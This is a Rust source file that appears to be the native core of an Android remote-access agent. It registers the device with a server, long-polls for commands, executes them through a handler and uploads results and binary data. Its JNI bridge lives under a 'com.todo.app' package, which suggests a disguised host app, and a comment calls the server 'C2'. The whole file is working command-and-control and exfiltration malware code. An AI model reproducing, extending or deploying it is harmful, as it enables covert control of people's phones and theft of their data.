// Session core for the Android agent. Zero external deps except `jni` (android only)
// and `libc` (sockets). No TLS, no allocator-heavy third parties — keeps the native
// footprint small.

pub mod sha;
pub mod base64;
pub mod crypt;
pub mod json;
pub mod protocol;
pub mod http;
pub mod handler;
pub mod jni_call;

use crate::jni_call::Jni;
use crate::json::Value;

pub struct Session {
    pub code: String,   // 10-digit pairing code (also the cipher key)
    pub host: String,   // server host
    pub port: u16,      // server port
    pub path: String,   // e.g. "/sync"
    pub interval: u64,  // idle sleep ms
    pub poll_secs: u32, // long-poll read timeout
    pub jni: Option<Jni>,
}

fn now_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

impl Session {
    fn hdr(&self) -> Vec<(&str, &str)> {
        vec![("Content-Type", "application/json"), ("X-Device", &self.code)]
    }

    pub fn device_info(&self) -> Value {
        let raw: Vec<u8> = if let Some(j) = &self.jni {
            j.device_info()
        } else {
            br#"{"os":"android"}"#.to_vec()
        };
        let mut info: Value =
            crate::json::parse(std::str::from_utf8(&raw).unwrap_or("{}")).unwrap_or(Value::Null);
        if let Value::Obj(ref mut m) = info {
            m.insert("code".into(), Value::Str(self.code.clone()));
            m.insert("ts".into(), Value::Num(now_ms() as f64));
            m.entry("agent".into()).or_insert(Value::Str("v1.0".into()));
        }
        info
    }

    pub fn register(&self) -> Result<(), String> {
        let payload = crate::json::to_string(&self.device_info()).into_bytes();
        let env = crate::protocol::build_up(&self.code, crate::protocol::T_REG, None, None, &payload);
        let resp = crate::http::post(&self.host, self.port, "/reg", &env, &self.hdr(), 10)?;
        if resp.status == 200 { Ok(()) } else { Err(format!("reg status {}", resp.status)) }
    }

    pub fn poll_once(&self) -> Result<Option<(String, Value)>, String> {
        let full = format!("{}?code={}&wait=8", self.path, self.code);
        let resp = crate::http::get(&self.host, self.port, &full, &self.hdr(), self.poll_secs)?;
        if resp.status == 404 { return Ok(None); }
        if resp.status != 200 { return Err(format!("poll status {}", resp.status)); }
        let env = crate::protocol::parse(&self.code, &resp.body)?;
        if env.typ == crate::protocol::T_CMD {
            let p = crate::protocol::payload_json(&env)?;
            let id = env.id.clone().unwrap_or_default();
            Ok(Some((id, p)))
        } else {
            Ok(None)
        }
    }

    pub fn send_result(&self, id: &str, payload: &[u8]) -> Result<(), String> {
        let env = crate::protocol::build_up(&self.code, crate::protocol::T_RES, Some(id), None, payload);
        let resp = crate::http::post(&self.host, self.port, "/res", &env, &self.hdr(), 10)?;
        if resp.status == 200 { Ok(()) } else { Err(format!("res status {}", resp.status)) }
    }

    pub fn send_bin(&self, id: &str, meta: &Value, payload: &[u8]) -> Result<(), String> {
        let env = crate::protocol::build_up(&self.code, crate::protocol::T_BIN, Some(id), Some(meta), payload);
        let resp = crate::http::post(&self.host, self.port, "/bin", &env, &self.hdr(), 10)?;
        if resp.status == 200 { Ok(()) } else { Err(format!("bin status {}", resp.status)) }
    }

    /// One cycle: register, then drain queued commands. Returns number processed.
    pub fn run_cycle(&self) -> Result<u32, String> {
        let _ = self.register();
        let mut count = 0;
        loop {
            match self.poll_once() {
                Ok(Some((id, cmd))) => {
                    let res = crate::handler::handle(&cmd, &self.jni, &id);
                    let _ = self.send_result(&id, &res);
                    count += 1;
                }
                Ok(None) => break,
                Err(e) => return Err(e),
            }
        }
        Ok(count)
    }

    pub fn run_forever(&self) {
        loop {
            match self.run_cycle() {
                Ok(n) if n == 0 => std::thread::sleep(std::time::Duration::from_millis(self.interval)),
                Ok(_) => std::thread::sleep(std::time::Duration::from_millis(100)),
                Err(_) => std::thread::sleep(std::time::Duration::from_secs(2)),
            }
        }
    }
}

// ---------------------------------------------------------------------------
// JNI entry points (Android only).
// ---------------------------------------------------------------------------
#[cfg(target_os = "android")]
mod bridge {
    use super::*;
    use jni::objects::{JClass, JString, JObject};
    use jni::JNIEnv;
    use std::sync::OnceLock;

    #[derive(Clone, Copy)]
    struct Sptr(*mut Session);
    unsafe impl Send for Sptr {}
    unsafe impl Sync for Sptr {}

    static SESSION: OnceLock<Sptr> = OnceLock::new();

    // Transport config cloned at init, so postResult/postBin can open a fresh
    // connection without touching the Box<Session> owned by the run_forever thread.
    #[derive(Clone)]
    struct Cfg { code: String, host: String, port: u16 }
    static CONFIG: OnceLock<Cfg> = OnceLock::new();

    // Java: Bridge.init(String host, int port, String code, Object bridge)
    #[no_mangle]
    pub extern "system" fn Java_com_todo_app_core_Bridge_init(
        mut env: JNIEnv,
        _class: JClass,
        host: JString,
        port: jni::sys::jint,
        code: JString,
        bridge_obj: JObject,
    ) {
        let host: String = env.get_string(&host).unwrap().into();
        let code: String = env.get_string(&code).unwrap().into();
        let port = port as u16;

        let raw_vm = env.get_java_vm().unwrap().get_java_vm_pointer();
        let gr = env.new_global_ref(bridge_obj).unwrap();

        let s = Box::new(Session {
            code: code.clone(),
            host: host.clone(),
            port,
            path: "/sync".to_string(),
            interval: 4000,
            poll_secs: 12,
            jni: Some(Jni::new(raw_vm, gr)),
        });
        let _ = CONFIG.set(Cfg { code, host, port });
        let _ = SESSION.set(Sptr(Box::into_raw(s)));
    }

    // Java: Bridge.start()
    #[no_mangle]
    pub extern "system" fn Java_com_todo_app_core_Bridge_start(_env: JNIEnv, _c: JClass) {
        let p = SESSION.get().copied().unwrap();
        let s: Box<Session> = unsafe { Box::from_raw(p.0) };
        std::thread::spawn(move || {
            let s = &*s;
            s.run_forever();
        });
    }

    // Java: Bridge.hb()  — send a heartbeat on demand (optional)
    #[no_mangle]
    pub extern "system" fn Java_com_todo_app_core_Bridge_hb(_env: JNIEnv, _c: JClass) {}

    // Java: Bridge.postResult(id, base64Payload)
    // Called from the Java worker thread to post a JSON result back to C2.
    #[no_mangle]
    pub extern "system" fn Java_com_todo_app_core_Bridge_postResult(
        mut env: JNIEnv,
        _c: JClass,
        id: jni::objects::JString,
        b64: jni::objects::JString,
    ) {
        let cfg = match CONFIG.get().cloned() { Some(x) => x, None => return };
        let id_s: Option<String> = env.get_string(&id).map(|s| s.into()).ok();
        let b64_s: Option<String> = env.get_string(&b64).map(|s| s.into()).ok();
        if let (Some(id_s), Some(b64_s)) = (id_s, b64_s) {
            let payload = match crate::base64::decode(&b64_s) { Some(x) => x, None => return };
            std::thread::spawn(move || {
                let code = cfg.code;
                let host = cfg.host;
                let port = cfg.port;
                let env = crate::protocol::build_up(&code, crate::protocol::T_RES, Some(&id_s), None, &payload);
                let hdr = vec![("Content-Type", "application/json"), ("X-Device", &code)];
                let _ = crate::http::post(&host, port, "/res", &env, &hdr, 10);
            });
        }
    }

    // Java: Bridge.postBin(id, base64Meta, base64Data)
    #[no_mangle]
    pub extern "system" fn Java_com_todo_app_core_Bridge_postBin(
        mut env: JNIEnv,
        _c: JClass,
        id: jni::objects::JString,
        meta_b64: jni::objects::JString,
        data_b64: jni::objects::JString,
    ) {
        let cfg = match CONFIG.get().cloned() { Some(x) => x, None => return };
        let id_s: Option<String> = env.get_string(&id).map(|s| s.into()).ok();
        let meta_s: Option<String> = env.get_string(&meta_b64).map(|s| s.into()).ok();
        let data_s: Option<String> = env.get_string(&data_b64).map(|s| s.into()).ok();
        if let (Some(id_s), Some(meta_s), Some(data_s)) = (id_s, meta_s, data_s) {
            let meta = crate::json::parse(&String::from_utf8_lossy(&crate::base64::decode(&meta_s).unwrap_or_default())).unwrap_or(crate::json::Value::Null);
            let payload = match crate::base64::decode(&data_s) { Some(x) => x, None => return };
            std::thread::spawn(move || {
                let code = cfg.code;
                let host = cfg.host;
                let port = cfg.port;
                let env = crate::protocol::build_up(&code, crate::protocol::T_BIN, Some(&id_s), Some(&meta), &payload);
                let hdr = vec![("Content-Type", "application/json"), ("X-Device", &code)];
                let _ = crate::http::post(&host, port, "/bin", &env, &hdr, 10);
            });
        }
    }
}
